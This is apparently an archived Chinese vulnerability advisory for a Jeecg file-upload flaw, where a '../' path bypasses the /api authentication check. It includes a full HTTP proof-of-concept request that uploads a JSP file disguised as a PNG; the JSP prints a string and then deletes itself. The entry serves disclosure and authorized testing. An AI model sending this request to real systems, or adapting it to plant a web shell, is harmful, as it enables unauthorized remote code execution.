---
title: Jeecg /api/../commonController.do 文件 文件上传漏洞
cve: ''
severity: 严重
type: 文件上传
vendor: jeecg
product: Jeecg
published: '2024-04-19'
poc: Public
language: http
source: https://gobysec.net/updates#Jeecg
biupoc_url: https://poc.biu.life/ti/u59ZzdYeIinDpwjD73uTg4TS_jDjwGKPom-7yj5gEMcqT7bzQ6NvcydSvHz8it8A06p6yOdTRH1iLVjW04XBSv0c6wpRXf932LLvGGzz4A
references:
- https://gobysec.net/updates#Jeecg
---

# Jeecg /api/../commonController.do 文件 文件上传漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/u59ZzdYeIinDpwjD73uTg4TS_jDjwGKPom-7yj5gEMcqT7bzQ6NvcydSvHz8it8A06p6yOdTRH1iLVjW04XBSv0c6wpRXf932LLvGGzz4A) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：严重
- **漏洞类型**：文件上传
- **影响产品**：Jeecg
- **收录日期**：2024-04-19
- **PoC 状态**：Public

## 描述

JEECG（J2EE Code Generation）是一款基于代码生成器的智能开发平台。引领新的开发模式(Online Coding-&gt;代码生成器-&gt;手工MERGE智能开发)，可以帮助解决Java项目90%的重复工作，让开发更多关注业务逻辑。既能快速提高开发效率，帮助公司节省人力成本，同时又不失灵活性。JEECG /commonController.do?parserXml文件存在文件上传漏洞，由于 /api 接口鉴权时未过滤路径遍历，攻击者可构造包含 ../ 的url绕过鉴权。攻击者可构造恶意请求利用 commonController 接口进行文件上传攻击实现远程代码执行。

## PoC

```http
POST /api/../commonController.do?parserXml HTTP/1.1
Host: x.x.x.x
Accept-Encoding: gzip, deflate
Content-Length: 463
User-Agent: Mozilla/2.0 (compatible; MSIE 3.01; Windows 95
Content-Type: multipart/form-data; boundary=----WebKitFormBoundarygcflwtei
Connection: close

------WebKitFormBoundarygcflwtei
Content-Disposition: form-data; "name="name"

zW9YCa.png
------WebKitFormBoundarygcflwtei
ontent-Disposition: form-data; name="documentTitle"

blank
------WebKitFormBoundarygcflwtei
Content-Disposition: form-data; name="file"; filename="zW9YCa.jsp"
Content-Type: image/png

<% out.println("HelloWorld");new java.io.File(application.getRealPath(request.getServletPath())).delete();%>
------WebKitFormBoundarygcflwtei--
```

独立文件：[`pocs/2024/2024_jeecg-api-commoncontroller-do-文件-文件上传漏洞.http`](../../pocs/2024/2024_jeecg-api-commoncontroller-do-文件-文件上传漏洞.http)


## 参考链接

- https://gobysec.net/updates#Jeecg
